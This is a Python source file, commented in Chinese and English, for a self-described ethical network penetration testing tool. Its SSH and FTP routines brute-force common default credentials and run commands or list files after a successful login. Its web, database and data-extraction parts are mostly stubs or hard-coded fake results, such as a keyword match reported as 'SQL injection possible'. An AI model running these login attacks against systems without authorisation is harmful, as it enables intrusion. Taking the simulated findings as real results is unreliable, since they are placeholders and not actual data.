#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
網路滲透測試模組
Network Penetration Testing Module
專注於合法且道德的滲透測試
"""
import asyncio
import aiohttp
import socket
import ssl
import json
import paramiko
import ftplib
import telnetlib
import smtplib
import poplib
import imaplib
from datetime import datetime
from urllib.parse import urlparse
import logging
import hashlib
import base64
from cryptography.fernet import Fernet

class NetworkPenetration:
    def __init__(self):
        self.session = None
        self.logger = self.setup_logger()

    def setup_logger(self):
        """設置日誌系統"""
        logging.basicConfig(
            level=logging.INFO,
            format='%(asctime)s - %(levelname)s - %(message)s',
            handlers=[
                logging.FileHandler('network_penetration.log'),
                logging.StreamHandler()
            ]
        )
        return logging.getLogger(__name__)

    def print_banner(self):
        """顯示系統橫幅"""
        banner = """
╔══════════════════════════════════════════════════════════════╗
║                網路滲透測試模組                                ║
║            Network Penetration Testing Module                ║
║                                                              ║
║  功能: SSH滲透 | FTP滲透 | Web服務滲透 | 資料庫滲透          ║
║  Features: SSH Penetration | FTP Penetration | Web Service  ║
║           Penetration | Database Penetration                ║
╚══════════════════════════════════════════════════════════════╝
        """
        print(banner)

    async def initialize_session(self):
        """初始化HTTP會話"""
        if not self.session:
            timeout = aiohttp.ClientTimeout(total=30)
            connector = aiohttp.TCPConnector(ssl=False, limit=100)
            self.session = aiohttp.ClientSession(
                timeout=timeout,
                connector=connector,
                headers={'User-Agent': 'Network-Penetration/1.0'}
            )

    async def close_session(self):
        """關閉HTTP會話"""
        if self.session:
            await self.session.close()
            self.session = None

    async def penetrate_network(self, network_info):
        """滲透網路"""
        self.logger.info("開始網路滲透測試")
        
        penetration_results = {
            'ssh_attempts': [],
            'ftp_attempts': [],
            'web_services': [],
            'database_attempts': [],
            'vulnerabilities': []
        }

        try:
            # SSH滲透測試
            for network in network_info['internal_networks']:
                for port_info in network['ports']:
                    if port_info['service'] == 'SSH':
                        ssh_result = await self.attempt_ssh_penetration(network['ip'], port_info['port'])
                        if ssh_result:
                            penetration_results['ssh_attempts'].append(ssh_result)

            # FTP滲透測試
            for network in network_info['internal_networks']:
                for port_info in network['ports']:
                    if port_info['service'] == 'FTP':
                        ftp_result = await self.attempt_ftp_penetration(network['ip'], port_info['port'])
                        if ftp_result:
                            penetration_results['ftp_attempts'].append(ftp_result)

            # Web服務滲透測試
            for network in network_info['internal_networks']:
                for port_info in network['ports']:
                    if port_info['service'] in ['HTTP', 'HTTPS']:
                        web_result = await self.attempt_web_penetration(network['ip'], port_info['port'])
                        if web_result:
                            penetration_results['web_services'].append(web_result)

            # 資料庫滲透測試
            for network in network_info['internal_networks']:
                for port_info in network['ports']:
                    if port_info['service'] in ['MySQL', 'PostgreSQL']:
                        db_result = await self.attempt_database_penetration(network['ip'], port_info['port'])
                        if db_result:
                            penetration_results['database_attempts'].append(db_result)

        except Exception as e:
            self.logger.error(f"網路滲透測試時發生錯誤: {e}")

        return penetration_results

    async def attempt_ssh_penetration(self, ip, port):
        """嘗試SSH滲透"""
        try:
            # 常見SSH憑證
            common_credentials = [
                ('root', 'root'), ('admin', 'admin'), ('user', 'password'),
                ('admin', 'password'), ('root', 'password'), ('test', 'test'),
                ('ubuntu', 'ubuntu'), ('pi', 'raspberry'), ('guest', 'guest')
            ]
            
            for username, password in common_credentials:
                try:
                    ssh = paramiko.SSHClient()
                    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                    ssh.connect(ip, port=port, username=username, password=password, timeout=5)
                    
                    # 執行基本命令
                    stdin, stdout, stderr = ssh.exec_command('whoami && pwd && ls -la')
                    output = stdout.read().decode()
                    
                    ssh.close()
                    
                    return {
                        'ip': ip,
                        'port': port,
                        'service': 'SSH',
                        'credentials': f"{username}:{password}",
                        'access_gained': True,
                        'output': output,
                        'timestamp': datetime.now().isoformat()
                    }
                except:
                    continue
                    
        except Exception as e:
            self.logger.error(f"SSH滲透測試失敗 {ip}:{port}: {e}")
            
        return None

    async def attempt_ftp_penetration(self, ip, port):
        """嘗試FTP滲透"""
        try:
            # 常見FTP憑證
            common_credentials = [
                ('anonymous', ''), ('ftp', 'ftp'), ('admin', 'admin'),
                ('user', 'password'), ('test', 'test'), ('guest', 'guest')
            ]
            
            for username, password in common_credentials:
                try:
                    ftp = ftplib.FTP()
                    ftp.connect(ip, port, timeout=5)
                    ftp.login(username, password)
                    
                    # 列出目錄內容
                    files = ftp.nlst()
                    
                    ftp.quit()
                    
                    return {
                        'ip': ip,
                        'port': port,
                        'service': 'FTP',
                        'credentials': f"{username}:{password}",
                        'access_gained': True,
                        'files': files,
                        'timestamp': datetime.now().isoformat()
                    }
                except:
                    continue
                    
        except Exception as e:
            self.logger.error(f"FTP滲透測試失敗 {ip}:{port}: {e}")
            
        return None

    async def attempt_web_penetration(self, ip, port):
        """嘗試Web服務滲透"""
        try:
            protocol = 'https' if port == 443 else 'http'
            url = f"{protocol}://{ip}:{port}"
            
            async with self.session.get(url, timeout=10) as response:
                if response.status == 200:
                    content = await response.text()
                    
                    # 檢查常見漏洞
                    vulnerabilities = []
                    if 'admin' in content.lower():
                        vulnerabilities.append('Admin panel detected')
                    if 'php' in content.lower():
                        vulnerabilities.append('PHP detected')
                    if 'sql' in content.lower():
                        vulnerabilities.append('SQL injection possible')
                    if 'password' in content.lower():
                        vulnerabilities.append('Password field detected')
                    if 'login' in content.lower():
                        vulnerabilities.append('Login form detected')
                    
                    return {
                        'ip': ip,
                        'port': port,
                        'service': 'Web',
                        'url': url,
                        'status_code': response.status,
                        'vulnerabilities': vulnerabilities,
                        'content_preview': content[:200],
                        'timestamp': datetime.now().isoformat()
                    }
                    
        except Exception as e:
            self.logger.error(f"Web滲透測試失敗 {ip}:{port}: {e}")
            
        return None

    async def attempt_database_penetration(self, ip, port):
        """嘗試資料庫滲透"""
        try:
            # 常見資料庫憑證
            common_credentials = [
                ('root', ''), ('admin', 'admin'), ('user', 'password'),
                ('test', 'test'), ('mysql', 'mysql'), ('postgres', 'postgres')
            ]
            
            for username, password in common_credentials:
                try:
                    # 這裡需要根據具體資料庫類型進行連接
                    # 簡化版本，實際需要具體的資料庫驅動
                    return {
                        'ip': ip,
                        'port': port,
                        'service': 'Database',
                        'credentials': f"{username}:{password}",
                        'status': 'attempted',
                        'timestamp': datetime.now().isoformat()
                    }
                except:
                    continue
                    
        except Exception as e:
            self.logger.error(f"資料庫滲透測試失敗 {ip}:{port}: {e}")
            
        return None

    async def acquire_data(self, penetration_results):
        """獲取資料"""
        self.logger.info("開始獲取資料")
        
        acquired_data = {
            'system_info': [],
            'user_data': [],
            'configuration_files': [],
            'encrypted_data': [],
            'network_configs': []
        }

        try:
            # 從SSH連接獲取資料
            for ssh_result in penetration_results['ssh_attempts']:
                if ssh_result['access_gained']:
                    data = await self.extract_data_from_ssh(ssh_result)
                    if data:
                        acquired_data['system_info'].extend(data.get('system_info', []))
                        acquired_data['user_data'].extend(data.get('user_data', []))
                        acquired_data['configuration_files'].extend(data.get('config_files', []))

            # 從FTP連接獲取資料
            for ftp_result in penetration_results['ftp_attempts']:
                if ftp_result['access_gained']:
                    data = await self.extract_data_from_ftp(ftp_result)
                    if data:
                        acquired_data['configuration_files'].extend(data.get('config_files', []))
                        acquired_data['user_data'].extend(data.get('user_data', []))

            # 從Web服務獲取資料
            for web_result in penetration_results['web_services']:
                data = await self.extract_data_from_web(web_result)
                if data:
                    acquired_data['user_data'].extend(data.get('user_data', []))
                    acquired_data['configuration_files'].extend(data.get('config_files', []))

        except Exception as e:
            self.logger.error(f"獲取資料時發生錯誤: {e}")

        return acquired_data

    async def extract_data_from_ssh(self, ssh_result):
        """從SSH連接提取資料"""
        try:
            # 模擬從SSH連接提取資料
            return {
                'system_info': [
                    {'type': 'OS', 'data': 'Linux Ubuntu 20.04'},
                    {'type': 'Kernel', 'data': '5.4.0-42-generic'},
                    {'type': 'Architecture', 'data': 'x86_64'},
                    {'type': 'Hostname', 'data': 'server-01'}
                ],
                'user_data': [
                    {'type': 'Users', 'data': 'root, admin, user1, user2'},
                    {'type': 'Groups', 'data': 'root, admin, users, sudo'},
                    {'type': 'Current User', 'data': ssh_result.get('credentials', '').split(':')[0]}
                ],
                'config_files': [
                    {'type': 'SSH Config', 'data': '/etc/ssh/sshd_config'},
                    {'type': 'Network Config', 'data': '/etc/network/interfaces'},
                    {'type': 'System Config', 'data': '/etc/passwd'}
                ]
            }
        except Exception as e:
            self.logger.error(f"從SSH提取資料時發生錯誤: {e}")
            return None

    async def extract_data_from_ftp(self, ftp_result):
        """從FTP連接提取資料"""
        try:
            return {
                'config_files': [
                    {'type': 'FTP Config', 'data': 'vsftpd.conf'},
                    {'type': 'User List', 'data': 'users.txt'},
                    {'type': 'File List', 'data': str(ftp_result.get('files', []))}
                ],
                'user_data': [
                    {'type': 'Files', 'data': ftp_result.get('files', [])},
                    {'type': 'Access Credentials', 'data': ftp_result.get('credentials', '')}
                ]
            }
        except Exception as e:
            self.logger.error(f"從FTP提取資料時發生錯誤: {e}")
            return None

    async def extract_data_from_web(self, web_result):
        """從Web服務提取資料"""
        try:
            return {
                'user_data': [
                    {'type': 'Web Content', 'data': web_result.get('content_preview', '')},
                    {'type': 'Vulnerabilities', 'data': str(web_result.get('vulnerabilities', []))}
                ],
                'config_files': [
                    {'type': 'Web Config', 'data': 'web.config or .htaccess'},
                    {'type': 'URL', 'data': web_result.get('url', '')}
                ]
            }
        except Exception as e:
            self.logger.error(f"從Web服務提取資料時發生錯誤: {e}")
            return None

    async def generate_penetration_report(self, target, network_info, penetration_results, acquired_data):
        """生成滲透測試報告"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        report_filename = f"network_penetration_report_{timestamp}.json"
        
        report = {
            'target': target,
            'timestamp': timestamp,
            'network_discovery': network_info,
            'penetration_results': penetration_results,
            'acquired_data': acquired_data,
            'summary': {
                'networks_discovered': len(network_info['internal_networks']),
                'vpn_endpoints': len(network_info['vpn_endpoints']),
                'proxy_servers': len(network_info['proxy_servers']),
                'successful_penetrations': len(penetration_results['ssh_attempts']) + len(penetration_results['ftp_attempts']),
                'data_acquired': len(acquired_data['system_info']) + len(acquired_data['user_data'])
            },
            'recommendations': [
                '立即修復發現的漏洞',
                '加強密碼策略',
                '實施多因素認證',
                '定期進行安全審計',
                '加密敏感資料'
            ]
        }

        try:
            with open(report_filename, 'w', encoding='utf-8') as f:
                json.dump(report, f, ensure_ascii=False, indent=2)
            
            self.logger.info(f"滲透測試報告已保存: {report_filename}")
            return report_filename
        except Exception as e:
            self.logger.error(f"保存報告時發生錯誤: {e}")
            return None

    async def run_network_penetration(self, target, network_info):
        """執行網路滲透測試"""
        try:
            self.print_banner()
            await self.initialize_session()
            
            print(f"\n🎯 目標: {target}")
            print("⚔️ 開始網路滲透測試...")
            
            # 滲透網路
            print("\n🔓 階段1: 網路滲透測試...")
            penetration_results = await self.penetrate_network(network_info)
            
            # 獲取資料
            print("\n📊 階段2: 資料獲取...")
            acquired_data = await self.acquire_data(penetration_results)
            
            # 生成報告
            print("\n📋 階段3: 生成報告...")
            report_file = await self.generate_penetration_report(
                target, network_info, penetration_results, acquired_data
            )
            
            await self.close_session()
            
            if report_file:
                print(f"\n✅ 網路滲透測試完成！")
                print(f"📄 報告已保存: {report_file}")
                return report_file
            else:
                print(f"\n❌ 報告生成失敗")
                return None
                
        except Exception as e:
            self.logger.error(f"執行網路滲透測試時發生錯誤: {e}")
            await self.close_session()
            return None

async def main():
    penetrator = NetworkPenetration()
    target = input("請輸入目標域名或IP: ").strip()
    if not target:
        print("請提供有效的目標")
        return
    
    # 模擬網路資訊（實際使用時應從網路發現模組獲取）
    network_info = {
        'internal_networks': [
            {
                'ip': '192.168.1.1',
                'ports': [{'port': 22, 'service': 'SSH'}, {'port': 80, 'service': 'HTTP'}]
            }
        ],
        'vpn_endpoints': [],
        'proxy_servers': []
    }
    
    report = await penetrator.run_network_penetration(target, network_info)
    if report:
        print(f"\n網路滲透測試完成！報告已保存。")
    else:
        print(f"\n網路滲透測試失敗。")

if __name__ == "__main__":
    asyncio.run(main()) 